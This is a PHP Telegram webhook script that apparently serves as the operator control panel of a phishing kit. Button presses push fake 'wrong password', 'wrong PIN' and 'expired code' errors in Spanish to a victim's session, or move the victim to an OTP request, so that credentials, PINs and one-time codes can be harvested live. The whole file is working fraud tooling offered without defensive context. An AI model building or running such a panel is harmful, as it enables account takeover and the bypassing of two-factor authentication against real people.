<?php
require_once __DIR__ . '/config.php';

$raw = file_get_contents('php://input');
$update = json_decode($raw ?: '', true);
if (!is_array($update) || empty($update['callback_query'])) {
    http_response_code(200);
    echo 'OK';
    exit;
}

$cb = $update['callback_query'];
$callbackId = $cb['id'] ?? '';
$data = $cb['data'] ?? '';
$messageId = $cb['message']['message_id'] ?? null;

$parts = explode(':', $data, 3);
if (count($parts) !== 3 || $parts[0] !== 'action') {
    telegram_request('answerCallbackQuery', [
        'callback_query_id' => $callbackId,
        'text' => '⚠️ Acción no reconocida',
    ]);
    exit;
}

$action = $parts[1];
$sessionId = preg_replace('/[^a-zA-Z0-9_-]/', '', $parts[2]);

$sessions = load_sessions();
if (!isset($sessions[$sessionId])) {
    telegram_request('answerCallbackQuery', [
        'callback_query_id' => $callbackId,
        'text' => '❌ Sesión no encontrada',
        'show_alert' => true,
    ]);
    exit;
}

$s = &$sessions[$sessionId];
$s['command_seq'] = ((int) ($s['command_seq'] ?? 0)) + 1;
$s['updated_at'] = date('Y-m-d H:i:s');

$feedbackText = '✅ Listo';
$statusLabel = '';

switch ($action) {
    case 'error_login':
        $s['command'] = 'error_login';
        $s['status'] = 'login';
        $s['error_message'] = 'El correo electrónico o la contraseña no son correctos. Inténtalo de nuevo.';
        $feedbackText = '❌ Error login enviado';
        $statusLabel = '❌ Error login enviado';
        break;

    case 'error_pin':
        $s['command'] = 'error_pin';
        $s['status'] = 'pin';
        $s['error_message'] = 'El PIN de 6 dígitos ingresado es incorrecto. Verifica e inténtalo de nuevo.';
        $feedbackText = '🔐 Error PIN enviado';
        $statusLabel = '🔐 Error PIN enviado';
        break;

    case 'pedir_otp':
        $s['command'] = 'pedir_otp';
        $s['status'] = 'congrats_identity';
        $s['error_message'] = '';
        $feedbackText = '📲 Pedir OTP activado';
        $statusLabel = '📲 Pedir OTP (Confeti -> Identidad -> Método)';
        break;

    case 'error_otp':
        $s['command'] = 'error_otp';
        $s['status'] = 'otp_entry';
        $s['error_message'] = 'El código de verificación ingresado no es válido o ha expirado.';
        $feedbackText = '⚠️ Error OTP enviado';
        $statusLabel = '⚠️ Error OTP enviado';
        break;

    default:
        $feedbackText = '⚠️ Acción inválida';
        break;
}

$s['last_extra_line'] = "📡 Última acción: <b>{$statusLabel}</b>";
save_sessions($sessions);

telegram_request('answerCallbackQuery', [
    'callback_query_id' => $callbackId,
    'text' => $feedbackText,
]);

$updatedMsg = build_session_telegram_text($s, $s['last_extra_line']);
send_session_control_message($sessionId, $updatedMsg, $messageId);

echo 'OK';
